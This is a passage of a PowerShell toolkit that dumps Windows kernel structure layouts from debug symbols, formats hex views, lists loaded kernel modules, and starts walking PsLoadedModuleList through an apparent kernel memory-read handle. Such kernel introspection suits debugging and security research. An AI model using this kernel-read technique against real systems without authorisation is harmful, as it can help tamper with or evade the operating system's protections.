                if (-not $KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $TI_GET_VALUE, $p)) {
                    return $null
                }
                $vt = [Marshal]::ReadInt16($p, 0)
                switch ($vt) {
                    16 { return [int64][Marshal]::ReadSByte($p, 8) }
                    17 { return [uint64][Marshal]::ReadByte($p, 8) }
                    2  { return [int64][Marshal]::ReadInt16($p, 8) }
                    18 { return [uint64][Marshal]::ReadUInt16($p, 8) }
                    3  { return [int64][Marshal]::ReadInt32($p, 8) }
                    19 { return [uint64][Marshal]::ReadUInt32($p, 8) }
                    20 { return [Marshal]::ReadInt64($p, 8) }
                    21 {
                        $buf = [byte[]]::new(8)
                        [Marshal]::Copy([IntPtr]($p.ToInt64() + 8), $buf, 0, 8)
                        return [BitConverter]::ToUInt64($buf, 0)
                    }
                    22 { return [int64][Marshal]::ReadInt32($p, 8) }
                    23 { return [uint64][Marshal]::ReadUInt32($p, 8) }
                    default {
                        $obj = [Marshal]::GetObjectForNativeVariant($p)
                        if ($null -ne $obj) { return $obj }
                        return $null
                    }
                }
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        function Resolve-TypeStr ([uint64]$mod, [uint32]$typeId, [int]$depth = 0) {
            if ($depth -gt 10) { return '...' }
            $tag = Get-TypeInfoDword $mod $typeId $TI_GET_SYMTAG
            if ($null -eq $tag) { return '?' }
            switch ([int]$tag) {
                $SymTagBaseType {
                    $bt  = Get-TypeInfoDword $mod $typeId $TI_GET_BASETYPE
                    $len = Get-TypeInfoQword $mod $typeId $TI_GET_LENGTH
                    $n   = if ($script:btMap.ContainsKey([int]$bt)) { $script:btMap[[int]$bt] } else { "bt$bt" }
                    if ($null -ne $len) { return "$n ($($len)B)" }
                    return $n
                }
                $SymTagPointerType {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE
                    if ($null -ne $inner) { return "PTR -> $(Resolve-TypeStr $mod $inner ($depth+1))" }
                    return 'PTR'
                }
                $SymTagArrayType {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE
                    $count = Get-TypeInfoDword $mod $typeId $TI_GET_COUNT
                    $iName = if ($null -ne $inner) { Resolve-TypeStr $mod $inner ($depth+1) } else { '?' }
                    return "$iName[$count]"
                }
                $SymTagEnum {
                    $name = Get-TypeInfoName $mod $typeId
                    if ($name) { return "ENUM -> $name" }
                    return 'ENUM'
                }
                $SymTagUDT {
                    $name = Get-TypeInfoName $mod $typeId
                    if ($name) { return $name }
                    return 'UDT'
                }
                $SymTagTypedef {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE
                    if ($null -ne $inner) { return Resolve-TypeStr $mod $inner ($depth+1) }
                    $name = Get-TypeInfoName $mod $typeId
                    if ($name) { return $name }
                    return 'TYPEDEF'
                }
                $SymTagFunctionType { return 'FUNCTION' }
                default { return "Tag$tag" }
            }
        }

    #endregion

    #region -- Internal resolvers (use the shared session) -----------

        function Resolve-StructFieldsInternal ([string]$cleanName) {
            $tryNames = @("_$cleanName", $cleanName)
            foreach ($tryName in $tryNames) {
                [Marshal]::WriteInt32($pSymbolInfo, 0, $SIZEOF_SYMBOL_INFO)
                [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)
                if (-not $KHNtApi::SymGetTypeFromName($hPseudo, $modBase, $tryName, $pSymbolInfo)) {
                    continue
                }

                $typeIndex  = [uint32][Marshal]::ReadInt32($pSymbolInfo, 4)
                $childCount = Get-TypeInfoDword $modBase $typeIndex $TI_GET_CHILDRENCOUNT
                if ($null -eq $childCount) { $childCount = 0 }

                $fcSize = 8 + (4 * [Math]::Max($childCount, 1))
                $pFC    = [Marshal]::AllocHGlobal($fcSize)
                [Marshal]::WriteInt32($pFC, 0, $childCount)
                [Marshal]::WriteInt32($pFC, 4, 0)

                $fields = [System.Collections.Generic.List[PSCustomObject]]::new()
                try {
                    if ($childCount -gt 0 -and
                        $KHNtApi::SymGetTypeInfo($hPseudo, $modBase, $typeIndex, $TI_FINDCHILDREN, $pFC)) {
                        for ($ci = 0; $ci -lt $childCount; $ci++) {
                            $childId     = [uint32][Marshal]::ReadInt32($pFC, 8 + ($ci * 4))
                            $fieldName   = Get-TypeInfoName $modBase $childId
                            if (-not $fieldName) { $fieldName = "field_$ci" }
                            $offset      = Get-TypeInfoDword $modBase $childId $TI_GET_OFFSET
                            $bitPos      = Get-TypeInfoDword $modBase $childId $TI_GET_BITPOSITION
                            $fieldTypeIdx = Get-TypeInfoDword $modBase $childId $TI_GET_TYPE
                            $typeName    = '?'
                            $fieldSize   = $null
                            if ($null -ne $fieldTypeIdx) {
                                $typeName  = [string](Resolve-TypeStr $modBase $fieldTypeIdx 0)
                                $fieldSize = Get-TypeInfoQword $modBase $fieldTypeIdx $TI_GET_LENGTH
                            }
                            $fields.Add([PSCustomObject]@{
                                Name   = [string]$fieldName
                                Offset = [string]$(if ($null -ne $offset) { "0x$($offset.ToString('X'))" } else { '?' })
                                Size   = $fieldSize
                                Type   = [string]$typeName
                                BitPos = $(if ($null -ne $bitPos) { $bitPos } else { $null })
                            })
                        }
                    }
                } finally { [Marshal]::FreeHGlobal($pFC) }
                return @($fields)
            }
            return @()
        }

        function Resolve-EnumMembersInternal ([string]$cleanName) {
            $tryNames = @("_$cleanName", $cleanName)
            foreach ($tryName in $tryNames) {
                [Marshal]::WriteInt32($pSymbolInfo, 0, $SIZEOF_SYMBOL_INFO)
                [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)
                if (-not $KHNtApi::SymGetTypeFromName($hPseudo, $modBase, $tryName, $pSymbolInfo)) {
                    continue
                }

                $typeIndex = [uint32][Marshal]::ReadInt32($pSymbolInfo, 4)
                $tag = Get-TypeInfoDword $modBase $typeIndex $TI_GET_SYMTAG

                # Unwrap typedef -> enum
                if ($tag -eq $SymTagTypedef) {
                    $inner = Get-TypeInfoDword $modBase $typeIndex $TI_GET_TYPE
                    if ($null -ne $inner) {
                        $innerTag = Get-TypeInfoDword $modBase $inner $TI_GET_SYMTAG
                        if ($innerTag -eq $SymTagEnum) {
                            $typeIndex = $inner; $tag = $innerTag
                        }
                    }
                }
                if ($tag -ne $SymTagEnum) { continue }

                $childCount = Get-TypeInfoDword $modBase $typeIndex $TI_GET_CHILDRENCOUNT
                if ($null -eq $childCount) { $childCount = 0 }

                $fcSize = 8 + (4 * [Math]::Max($childCount, 1))
                $pFC    = [Marshal]::AllocHGlobal($fcSize)
                [Marshal]::WriteInt32($pFC, 0, $childCount)
                [Marshal]::WriteInt32($pFC, 4, 0)

                $members = [System.Collections.Generic.List[PSCustomObject]]::new()
                try {
                    if ($childCount -gt 0 -and
                        $KHNtApi::SymGetTypeInfo($hPseudo, $modBase, $typeIndex, $TI_FINDCHILDREN, $pFC)) {
                        for ($ci = 0; $ci -lt $childCount; $ci++) {
                            $childId     = [uint32][Marshal]::ReadInt32($pFC, 8 + ($ci * 4))
                            $memberName  = Get-TypeInfoName $modBase $childId
                            if (-not $memberName) { $memberName = "member_$ci" }
                            $memberValue = Get-TypeInfoEnumValue $modBase $childId
                            $hexStr = if ($null -ne $memberValue) {
                                "0x$(([uint64][Convert]::ToUInt64($memberValue)).ToString('X'))"
                            } else { '?' }
                            $members.Add([PSCustomObject]@{
                                Name  = [string]$memberName
                                Value = $memberValue
                                Hex   = $hexStr
                            })
                        }
                    }
                } finally { [Marshal]::FreeHGlobal($pFC) }
                return @($members)
            }
            return @()
        }

    #endregion

    #region -- Cached wrappers ---------------------------------------

        function Normalize-TypeName ([string]$name) {
            if ([string]::IsNullOrWhiteSpace($name)) { return $null }
            return $name.Trim().TrimStart('_')
        }

        function Get-CachedInfo ([string]$rawName) {
            $clean = Normalize-TypeName $rawName
            if (-not $clean) { return @() }
            if ($infoCache.ContainsKey($clean)) {
                $stats.CacheHits++
                return $infoCache[$clean]
            }
            [void]$parsedTypes.Add($clean)
            $stats.ParsedOnce++
            $fields = @()
            try {
                $fields = @(Resolve-StructFieldsInternal $clean)
            } catch {
                Write-Warning "Failed to parse _${clean}: $($_.Exception.Message)"
            }
            $infoCache[$clean] = $fields
            return $fields
        }

        function Get-CachedEnum ([string]$rawName) {
            $clean = Normalize-TypeName $rawName
            if (-not $clean) { return @() }
            if ($enumCache.ContainsKey($clean)) {
                $stats.CacheHits++
                return $enumCache[$clean]
            }
            $members = @()
            try { $members = @(Resolve-EnumMembersInternal $clean) } catch {}
            $enumCache[$clean] = $members
            return $members
        }

    #endregion

    #region -- Tree display helpers ----------------------------------

        function Test-Scalar ([string]$name) {
            if (-not $name) { return $true }
            if ($stopSet.Contains($name)) { return $true }
            return ($name -match '^(U?INT\d*|U?LONG\d*|U?SHORT|U?CHAR|VOID|BOOL(EAN)?|BYTE|W?CHAR|WORD|DWORD|QWORD|SIZE_T|PVOID|HANDLE|NTSTATUS|HRESULT|KIRQL|KPRIORITY|CCHAR|KAFFINITY|KPROCESSOR_MODE|SINGLE|DOUBLE|ANSI_STRING)\b')
        }

        function Test-IsHelper ([string]$name) {
            return $helperSet.Contains($name)
        }

        function Get-ChildName ([string]$typeStr) {
            if ([string]::IsNullOrWhiteSpace($typeStr)) { return $null }
            if ($typeStr -match '(?:PTR\s*->\s*)?_?([A-Za-z0-9_]+)') {
                return (Normalize-TypeName $Matches[1])
            }
            return $null
        }

        function Test-IsPointer ([string]$typeStr) {
            return ($typeStr -match '^\s*PTR\s*->')
        }

        function Fmt-Off ($off) {
            if ($null -eq $off) { return '0x???' }
            if ($off -is [string]) {
                if ($off.StartsWith('0x', [System.StringComparison]::OrdinalIgnoreCase)) { return $off }
                $parsed = 0
                if ([int]::TryParse($off, [ref]$parsed)) { return '0x' + $parsed.ToString('X') }
                return "0x($off)"
            }
            try { return '0x' + ([int64]$off).ToString('X') } catch { return '0x???' }
        }

        function Save-Origin ([string]$clean, [string]$parent, [string]$field, [string]$offStr, [bool]$isPtr) {
            if (-not $originMeta.ContainsKey($clean)) {
                $originMeta[$clean] = [PSCustomObject]@{
                    Parent = $parent; Field = $field; Offset = $offStr; IsPointer = $isPtr
                }
            }
        }

        function Format-Origin ([string]$clean) {
            if (-not $originMeta.ContainsKey($clean)) { return '' }
            $o = $originMeta[$clean]
            if ([string]::IsNullOrEmpty($o.Parent)) { return '' }
            $kind = if ($o.IsPointer) { 'PTR' } else { 'EMBED' }
            return "  [from _$($o.Parent) + $($o.Offset) .$($o.Field), $kind]"
        }

        function Get-DepthIndent ([int]$depth) {
            if ($depth -le 0) { return '  ' }
            $sb = [System.Text.StringBuilder]::new('  ')
            for ($d = 0; $d -lt $depth; $d++) { [void]$sb.Append("$VLINE  ") }
            return $sb.ToString()
        }

    #endregion

    #region -- Get-SharedNames (with MinSharedFields + helper filter) -

        function Get-SharedNames ([object[]]$roots, [int]$horizon) {
            $counts    = [System.Collections.Generic.Dictionary[string,int]]::new([System.StringComparer]::OrdinalIgnoreCase)
            $seenEdges = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
            $work      = [System.Collections.Generic.Queue[object]]::new()

            foreach ($r in $roots) {
                if (-not $expanded.Contains($r.Name)) {
                    $work.Enqueue([PSCustomObject]@{ Name = $r.Name; Depth = 0 })
                }
            }

            while ($work.Count -gt 0) {
                $curr = $work.Dequeue()
                if ($curr.Depth -ge $horizon) { continue }

                foreach ($f in (Get-CachedInfo $curr.Name)) {
                    if (-not $f -or [string]::IsNullOrWhiteSpace($f.Type)) { continue }
                    if ($f.Type -match '^ENUM\s*->') { continue }

                    $child = Get-ChildName $f.Type
                    if (-not $child -or (Test-Scalar $child)) { continue }
                    if ($expanded.Contains($child) -or $promoted.Contains($child)) { continue }

                    # Skip helpers from the shared scan - they go to helper wave
                    if (Test-IsHelper $child) { continue }

                    if (-not $seenEdges.Add("$($curr.Name)->$child")) { continue }

                    if ($counts.ContainsKey($child)) { $counts[$child]++ }
                    else { $counts[$child] = 1 }

                    if ($curr.Depth + 1 -lt $horizon) {
                        $work.Enqueue([PSCustomObject]@{ Name = $child; Depth = $curr.Depth + 1 })
                    }
                }
            }

            $shared = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
            foreach ($kvp in $counts.GetEnumerator()) {
                if ($kvp.Value -gt 1) {
                    # Only promote if complex enough
                    $childFields = @(Get-CachedInfo $kvp.Key)
                    if ($childFields.Count -ge $MinSharedFields) {
                        [void]$shared.Add($kvp.Key)
                    }
                    # else: too small + not in helper list = expand inline first time, "see above" after
                }
            }
            return $shared
        }

    #endregion

    #region -- Write-Section -----------------------------------------

        function Write-Section (
            [object]$node,
            [System.Collections.Generic.HashSet[string]]$sharedSet,
            [System.Collections.Generic.Queue[object]]$laterQueue,
            [int]$depth,
            [int]$wave,
            [bool]$isHelperWave = $false
        ) {
            $clean = Normalize-TypeName $node.Name
            if (-not $clean -or $expanded.Contains($clean) -or $visiting.Contains($clean)) { return }

            $fields = @(Get-CachedInfo $clean)
            if ($fields.Count -eq 0) { return }

            [void]$visiting.Add($clean)
            $stats.Sections++
            $stats.Types++
            $stats.Fields += $fields.Count

            $pad     = Get-DepthIndent $depth
            $enumPad = "${pad}    "

            if ($depth -gt 0) {
                $itemOrigin = Format-Origin $clean
                $subPad     = Get-DepthIndent ($depth - 1)
                Write-Host "${subPad}${PARSED_SUB}_${clean}  (d=$depth, $($fields.Count) fields)${itemOrigin}" -ForegroundColor Yellow
            }

            for ($i = 0; $i -lt $fields.Count; $i++) {
                $f = $fields[$i]
                if (-not $f) { continue }

                $connector    = if ($i -eq $fields.Count - 1) { $LAST } else { $BRANCH }
                $offStr       = (Fmt-Off $f.Offset).PadRight(6)
                $namePad      = ([string]$f.Name).PadRight(32)
                $sizePad      = "[$($f.Size)]".PadRight(8)
                $tag          = ''
                $isEnum       = $false
                $enumMembers  = @()
                $expandInline = $null

                if ($f.Type -match '^ENUM\s*->\s*(.+)$') {
                    $isEnum      = $true
                    $enumMembers = @(Get-CachedEnum $Matches[1].Trim())
                    if ($enumMembers.Count -gt 0) { $tag = "  ($($enumMembers.Count) enum values)" }
                }
                else {
                    $childName = Get-ChildName $f.Type
                    if ($childName -and -not (Test-Scalar $childName)) {
                        $childFields = @(Get-CachedInfo $childName)
                        if ($childFields.Count -gt 0) {
                            $isPtr = Test-IsPointer $f.Type
                            Save-Origin -clean $childName -parent $clean -field $f.Name `
                                        -offStr (Fmt-Off $f.Offset) -isPtr $isPtr

                            if ($expanded.Contains($childName) -or $visiting.Contains($childName)) {
                                # -- Already parsed somewhere --
                                $tag = "  >> see above (_$childName)"
                            }
                            elseif (-not $isHelperWave -and (Test-IsHelper $childName)) {
                                # -- Known helper: defer to final helper wave --
                                $tag = "  >> helper (end wave)"
                                if (-not $helperQueue.ContainsKey($childName)) {
                                    $helperQueue[$childName] = [PSCustomObject]@{
                                        Name       = $childName
                                        FieldCount = $childFields.Count
                                    }
                                    $stats.HelperDeferred++
                                }
                            }
                            elseif ($sharedSet -and $sharedSet.Contains($childName) -and $childName -ne $clean) {
                                # -- Shared complex type: promote to next wave --
                                $tag = "  >> shared (wave $($wave + 1) root)"
                                [void]$seenShared.Add($childName)
                                if ($promoted.Add($childName)) {
                                    $laterQueue.Enqueue([PSCustomObject]@{
                                        Name       = $childName
                                        FieldCount = $childFields.Count
                                    })
                                    $stats.Deferred++
                                }
                            }
                            elseif ($promoted.Contains($childName)) {
                                # -- Already queued in an earlier wave --
                                $tag = "  >> queued (later wave)"
                            }
                            elseif ($depth -lt $effectiveMaxDepth) {
                                # -- Unique: expand inline --
                                $tag = "  ($($childFields.Count) fields)"
                                $expandInline = [PSCustomObject]@{
                                    Name       = $childName
                                    FieldCount = $childFields.Count
                                }
                            }
                            else {
                                # -- Max depth: defer --
                                $tag = '  (max depth)'
                                if (-not $expanded.Contains($childName) -and $promoted.Add($childName)) {
                                    $laterQueue.Enqueue([PSCustomObject]@{
                                        Name       = $childName
                                        FieldCount = $childFields.Count
                                    })
                                    $stats.DepthDeferred++
                                }
                            }
                        }
                    }
                }

                Write-Host "${pad}${connector}${offStr} ${namePad}${sizePad}$($f.Type)${tag}"

                if ($isEnum) {
                    foreach ($m in $enumMembers) {
                        Write-Host "${enumPad}$($m.Name) = $($m.Value) [$($m.Hex)]" -ForegroundColor DarkCyan
                    }
                }

                if ($null -ne $expandInline -and
                    -not $expanded.Contains($expandInline.Name) -and
                    -not $visiting.Contains($expandInline.Name) -and
                    -not $promoted.Contains($expandInline.Name)) {
                    $stats.InlineCount++
                    Write-Section -node $expandInline -sharedSet $sharedSet `
                                  -laterQueue $laterQueue -depth ($depth + 1) `
                                  -wave $wave -isHelperWave $isHelperWave
                }
            }

            if ($depth -gt 0) {
                Write-Host "${pad}${LAST}end _${clean}" -ForegroundColor DarkGray
            }

            [void]$visiting.Remove($clean)
            [void]$expanded.Add($clean)
        }

    #endregion

        # ===========================================================
        #  PHASE 4 - Wave processing loop
        # ===========================================================
        $root       = Normalize-TypeName $TypeName
        $rootFields = @(Get-CachedInfo $root)
        Save-Origin -clean $root -parent '' -field '' -offStr '' -isPtr $false

        Write-Host ''
        Write-Host "  Struct Tree: _${root}  (MaxDepth ${depthLabel}, ScanDepth ${scanLabel}, MinShared ${MinSharedFields})" -ForegroundColor Cyan
        Write-Host "  Helpers: $($helperSet.Count) types in pre-filter  |  StopTypes: $($stopSet.Count)" -ForegroundColor DarkGray
        Write-Host "  $($HLINE * 72)" -ForegroundColor DarkGray

        $waveQueue = [System.Collections.Generic.Queue[object]]::new()
        $waveQueue.Enqueue([PSCustomObject]@{ Name = $root; FieldCount = $rootFields.Count })

        $wave = 0

        # -- Main waves (non-helper) --
        while ($waveQueue.Count -gt 0) {
            $wave++
            $stats.Waves++

            $batch = [System.Collections.Generic.List[object]]::new()
            while ($waveQueue.Count -gt 0) {
                $candidate = $waveQueue.Dequeue()
                if (-not $expanded.Contains($candidate.Name)) {
                    $batch.Add($candidate)
                }
            }
            if ($batch.Count -eq 0) { continue }

            $sharedSet = Get-SharedNames -roots $batch.ToArray() -horizon $effectiveScanDepth
            $nextWave  = [System.Collections.Generic.Queue[object]]::new()

            foreach ($rootNode in ($batch | Sort-Object -Property FieldCount -Descending)) {
                if ($expanded.Contains($rootNode.Name)) { continue }
                $secFields = @(Get-CachedInfo $rootNode.Name)
                if ($secFields.Count -eq 0) { continue }

                $originStr = Format-Origin $rootNode.Name
                if ($wave -eq 1 -and $rootNode.Name -eq $root) {
                    Write-Host
                    Write-Host "  ${PARSED_ROOT}[Wave $wave] _$($rootNode.Name)  ($($secFields.Count) fields)" -ForegroundColor Yellow
                } else {
                    Write-Host
                    Write-Host "  ${PARSED_ROOT}[Wave $wave] _$($rootNode.Name)  ($($secFields.Count) fields)${originStr}" -ForegroundColor Magenta
                }

                Write-Section -node $rootNode -sharedSet $sharedSet `
                              -laterQueue $nextWave -depth 0 -wave $wave
            }

            while ($nextWave.Count -gt 0) {
                $waveQueue.Enqueue($nextWave.Dequeue())
            }
        }

        # -- Final helper wave(s) --
        $helperBatch = @($helperQueue.Values |
            Where-Object { -not $expanded.Contains($_.Name) } |
            Sort-Object -Property FieldCount -Descending)

        if ($helperBatch.Count -gt 0) {
            $wave++
            $stats.Waves++

            Write-Host
            Write-Host "  $($HLINE * 72)" -ForegroundColor DarkGray
            Write-Host "  HELPER TYPES  ($($helperBatch.Count) types deferred to final wave)" -ForegroundColor DarkYellow
            Write-Host "  $($HLINE * 72)" -ForegroundColor DarkGray

            # Helpers don't do shared detection - they all parse inline with their own subs
            $emptyShared = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
            $helperLater = [System.Collections.Generic.Queue[object]]::new()

            foreach ($hNode in $helperBatch) {
                if ($expanded.Contains($hNode.Name)) { continue }
                $hFields = @(Get-CachedInfo $hNode.Name)
                if ($hFields.Count -eq 0) { continue }

                $originStr = Format-Origin $hNode.Name
                Write-Host
                Write-Host "  ${PARSED_ROOT}[Wave $wave Helper] _$($hNode.Name)  ($($hFields.Count) fields)${originStr}" -ForegroundColor DarkYellow

                Write-Section -node $hNode -sharedSet $emptyShared `
                              -laterQueue $helperLater -depth 0 `
                              -wave $wave -isHelperWave $true
            }

            # Any sub-types discovered inside helpers that aren't yet expanded
            while ($helperLater.Count -gt 0) {
                $wave++
                $stats.Waves++

                $extraBatch = [System.Collections.Generic.List[object]]::new()
                while ($helperLater.Count -gt 0) {
                    $ex = $helperLater.Dequeue()
                    if (-not $expanded.Contains($ex.Name)) { $extraBatch.Add($ex) }
                }
                if ($extraBatch.Count -eq 0) { continue }

                $extraShared = Get-SharedNames -roots $extraBatch.ToArray() -horizon $effectiveScanDepth
                $extraNext   = [System.Collections.Generic.Queue[object]]::new()

                foreach ($exNode in ($extraBatch | Sort-Object -Property FieldCount -Descending)) {
                    if ($expanded.Contains($exNode.Name)) { continue }
                    $exFields = @(Get-CachedInfo $exNode.Name)
                    if ($exFields.Count -eq 0) { continue }

                    $originStr = Format-Origin $exNode.Name
                    Write-Host
                    Write-Host "  ${PARSED_ROOT}[Wave $wave] _$($exNode.Name)  ($($exFields.Count) fields)${originStr}" -ForegroundColor Magenta

                    Write-Section -node $exNode -sharedSet $extraShared `
                                  -laterQueue $extraNext -depth 0 `
                                  -wave $wave -isHelperWave $true
                }

                while ($extraNext.Count -gt 0) {
                    $helperLater.Enqueue($extraNext.Dequeue())
                }
            }
        }

        # -- Stats --
        $unresolved = @($seenShared | Where-Object { -not $expanded.Contains($_) } | Sort-Object)

        Write-Host ''
        Write-Host "  $($HLINE * 72)" -ForegroundColor DarkGray
        Write-Host "  $($stats.Waves) waves | $($stats.Sections) sections | $($stats.Types) types | $($stats.Fields) fields" -ForegroundColor DarkGray
        Write-Host "  $($stats.InlineCount) inline | $($stats.Deferred) shared promoted | $($stats.HelperDeferred) helpers deferred | $($stats.DepthDeferred) depth deferred" -ForegroundColor DarkGray
        Write-Host "  Parse: $($stats.ParsedOnce) unique structs | $($stats.CacheHits) cache hits | MinShared: $MinSharedFields" -ForegroundColor DarkGray
        if ($unresolved.Count -gt 0) {
            Write-Host "  Unresolved shared ($($unresolved.Count)): $($unresolved -join ', ')" -ForegroundColor DarkYellow
        }
        Write-Host ''

    } finally {
        if ($null -ne $pSymbolInfo) {
            Release-IntPtr -handle $pSymbolInfo -Method HGlobal
        }
        [void]$KHNtApi::SymCleanup($hPseudo)
    }
}
function Format-HexView {
    [CmdletBinding(DefaultParameterSetName = "ByteArray")]
    param (
        # Parameter Set 1: Standard Byte Array Input
        [Parameter(Mandatory = $true, ValueFromPipeline = $true, ParameterSetName = "ByteArray")]
        [byte[]]$Data,

        # Parameter Set 2: Direct Unmanaged Pointer Input
        [Parameter(Mandatory = $true, Position = 0, ParameterSetName = "Pointer")]
        [IntPtr]$Address,

        [Parameter(Mandatory = $true, Position = 1, ParameterSetName = "Pointer")]
        [int]$Size,

        [ValidateSet("4x", "8x", "16x")]
        [string]$Mode = "8x"
    )

    begin {
        $fullBuffer = [System.Collections.Generic.List[byte]]::new()
        $Count = [int]($Mode.Replace("x", ""))
        
        if ($PsCmdlet.ParameterSetName -eq "Pointer") {
            if ($Address -eq [IntPtr]::Zero -or $Size -le 0) {
                Write-Error "Invalid memory pointer address or size requested."
                return
            }
            $tempArray = [byte[]]::new($Size)
            [Marshal]::Copy($Address, $tempArray, 0, $Size)
            $fullBuffer.AddRange($tempArray)
        }
    }
    process {
        # Validated: Null check keeps 0x00 bytes intact through pipeline unrolling
        if ($PsCmdlet.ParameterSetName -eq "ByteArray" -and $null -ne $Data) {
            $fullBuffer.AddRange($Data)
        }
    }
    end {
        if ($fullBuffer.Count -eq 0) {
            Write-Warning "Hex view buffer is empty."
            return
        }

        Write-Host "--- Total: $($fullBuffer.Count) bytes | Alignment: $Mode ---" -ForegroundColor Cyan
        
        for ($i = 0; $i -lt $fullBuffer.Count; $i += $Count) {
            $remaining = [Math]::Min($Count, $fullBuffer.Count - $i)
            
            $hexElements = [string[]]::new($remaining)
            for ($j = 0; $j -lt $remaining; $j++) {
                $hexElements[$j] = "{0:X2}" -f $fullBuffer[$i + $j]
            }
            
            $hexPart = $hexElements -join " "
            "{0:X4} : {1}" -f $i, $hexPart
        }
    }
}
function Assert-KernelHandle {
    param([Parameter(Mandatory)][IntPtr]$Handle)
    if ($Handle -eq [IntPtr]::Zero) {
        throw "Invalid KernelHelper handle (IntPtr.Zero)."
    }
}
function Get-KernelModuleList {
    <#
    .SYNOPSIS
        Returns loaded kernel modules with base/end/name for VA->module resolution.
        Uses $KHNtApi::RtlQueryModuleInformation (ntdll.dll).
    #>
    
    #param([Parameter(Mandatory)]
    #[IntPtr]$Handle)

    $entrySize = [UInt32]0x110
    [UInt32]$reqSize = $entrySize * 512
    $buf = [Marshal]::AllocHGlobal($reqSize)

    try {
        $status = $KHNtApi::RtlQueryModuleInformation([ref]$reqSize, $entrySize, $buf)
        if ($status -ne 0) {
            [Marshal]::FreeHGlobal($buf)
            $reqSize = $entrySize * 1024
            $buf = [Marshal]::AllocHGlobal($reqSize)
            $status = $KHNtApi::RtlQueryModuleInformation([ref]$reqSize, $entrySize, $buf)
            if ($status -ne 0) { throw ("RtlQueryModuleInformation failed: 0x{0:X8}" -f $status) }
        }

        $moduleCount = [Math]::Floor($reqSize / $entrySize)
        $modules = [System.Collections.Generic.List[PSCustomObject]]::new($moduleCount)

        for ($i = 0; $i -lt $moduleCount; $i++) {
            $entry = [IntPtr]($buf.ToInt64() + ($i * $entrySize))

            $imgBase  = [Int64][Marshal]::ReadInt64($entry, 0x00)
            $imgSize  = [Int64][Marshal]::ReadInt32($entry, 0x08)
            $fnameOff = [UInt16][Marshal]::ReadInt16($entry, 0x0C)
            $fullPath = [Marshal]::PtrToStringAnsi([IntPtr]($entry.ToInt64() + 0x0E))

            $shortName = if ($fnameOff -gt 0 -and $fnameOff -lt $fullPath.Length) {
                $fullPath.Substring($fnameOff)
            } elseif ($fullPath.Contains('\')) {
                $fullPath.Substring($fullPath.LastIndexOf('\') + 1)
            } else { $fullPath }

            $modules.Add([PSCustomObject]@{
                Name      = $shortName
                ImageBase = $imgBase
                ImageEnd  = $imgBase + $imgSize
                ImageSize = $imgSize
                FullPath  = $fullPath
            })
        }

        return $modules
    }
    finally {
        [Marshal]::FreeHGlobal($buf)
    }
}
function Get-KernelDriverList {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle,

        [Parameter(Mandatory = $false, Position = 0)]
        [string]$DriverName
    )

    if (-not ([PSTypeName]'KldrDataTableEntry').Type) {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

[StructLayout(LayoutKind.Explicit, Size = 0xA0)]
public struct KldrDataTableEntry
{
    [FieldOffset(0x00)] public long Flink;
    [FieldOffset(0x08)] public long Blink;
    [FieldOffset(0x10)] public long ExceptionTable;
    [FieldOffset(0x18)] public uint ExceptionTableSize;
    [FieldOffset(0x20)] public long GpValue;
    [FieldOffset(0x28)] public long NonPagedDebugInfo;
    [FieldOffset(0x30)] public long DllBase;
    [FieldOffset(0x38)] public long EntryPoint;
    [FieldOffset(0x40)] public uint SizeOfImage;

    [FieldOffset(0x48)] public ushort FullDllNameLength;
    [FieldOffset(0x4A)] public ushort FullDllNameMaximumLength;
    [FieldOffset(0x50)] public long FullDllNameBuffer;

    [FieldOffset(0x58)] public ushort BaseDllNameLength;
    [FieldOffset(0x5A)] public ushort BaseDllNameMaximumLength;
    [FieldOffset(0x60)] public long BaseDllNameBuffer;

    [FieldOffset(0x68)] public uint Flags;
    [FieldOffset(0x6C)] public ushort LoadCount;
    [FieldOffset(0x6E)] public ushort U1EntireField;

    [FieldOffset(0x70)] public long SectionPointer;
    [FieldOffset(0x78)] public uint CheckSum;
    [FieldOffset(0x7C)] public uint CoverageSectionSize;
    [FieldOffset(0x80)] public long CoverageSection;
    [FieldOffset(0x88)] public long LoadedImports;
    [FieldOffset(0x90)] public long Spare;
    [FieldOffset(0x98)] public uint SizeOfImageNotRounded;
    [FieldOffset(0x9C)] public uint TimeDateStamp;

    public int SignatureLevel { get { return U1EntireField & 0x000F; } }
    public int SignatureType  { get { return (U1EntireField >> 4) & 0x0007; } }
    public int Frozen         { get { return (U1EntireField >> 7) & 0x0003; } }
    public int HotPatch       { get { return (U1EntireField >> 9) & 0x0001; } }
    public int UnusedBits     { get { return (U1EntireField >> 10) & 0x003F; } }
}
"@
}

    $results = [System.Collections.Generic.List[PSObject]]::new()

    $ntMod = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
    $loadedModuleRva = Resolve-SymbolRva -FunctionName 'PsLoadedModuleList' -ErrorAction SilentlyContinue

    if (-not $ntMod -or -not $ntMod.ImageBase -or -not $loadedModuleRva -or [Int64]$loadedModuleRva -eq 0L) {
        Write-Warning "[Get-KernelDriverList] Failed to resolve ntoskrnl.exe base or PsLoadedModuleList RVA."
        return $null
    }

    $ntBase   = [Int64]$ntMod.ImageBase
    $listHead = $ntBase + [Int64]$loadedModuleRva

    $headRaw = Invoke-VARead -Handle $Handle -VA $listHead -BlockSize 8
    if ($null -eq $headRaw -or $headRaw.Length -lt 8) {
        Write-Error "[Get-KernelDriverList] Failed to read PsLoadedModuleList head at 0x$($listHead.ToString('X'))."
        return @()
    }

    $currentEntry = [BitConverter]::ToInt64($headRaw, 0)
    $visited      = [System.Collections.Generic.HashSet[Int64]]::new()

    while ($currentEntry -ne $listHead -and $currentEntry -ne 0L) {
        if (-not $visited.Add($currentEntry)) {
            Write-Warning "[Get-KernelDriverList] Detected cycle in PsLoadedModuleList at 0x$($currentEntry.ToString('X')); stopping traversal."
            break
        }

